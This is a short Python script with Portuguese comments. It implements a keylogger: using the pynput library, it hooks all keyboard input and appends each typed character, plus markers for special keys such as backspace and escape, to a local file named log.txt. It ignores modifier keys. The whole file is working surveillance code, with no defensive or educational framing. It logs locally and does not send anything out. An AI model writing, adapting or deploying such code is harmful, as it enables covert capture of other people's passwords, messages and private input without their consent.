from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

def on_press(key):
    try:
        # Tenta capturar o caractere (funciona para letras, números e numpad)
        if key.char is not None:
            with open("log.txt", "a", encoding="utf-8") as f:
                f.write(key.char)
        else:
            # Se char for None, trata como tecla especial
            raise AttributeError
            
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            # Verifica se a tecla tem o atributo 'name' antes de usar
            if hasattr(key, 'name'):
                if key == keyboard.Key.space:
                    f.write(" ")
                elif key == keyboard.Key.enter:
                    f.write("\n")
                elif key == keyboard.Key.tab:
                    f.write("\t")
                elif key == keyboard.Key.backspace:
                    f.write("[BACKSPACE]")
                elif key == keyboard.Key.esc:
                    f.write("[ESC]")
                elif key in IGNORAR:
                    pass
                else:
                    f.write(f"[{key.name}]\n")
            else:
                # Se não tiver 'name' (ex: numpad sem char), tenta usar a representação
                f.write(f"[{key}]\n")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
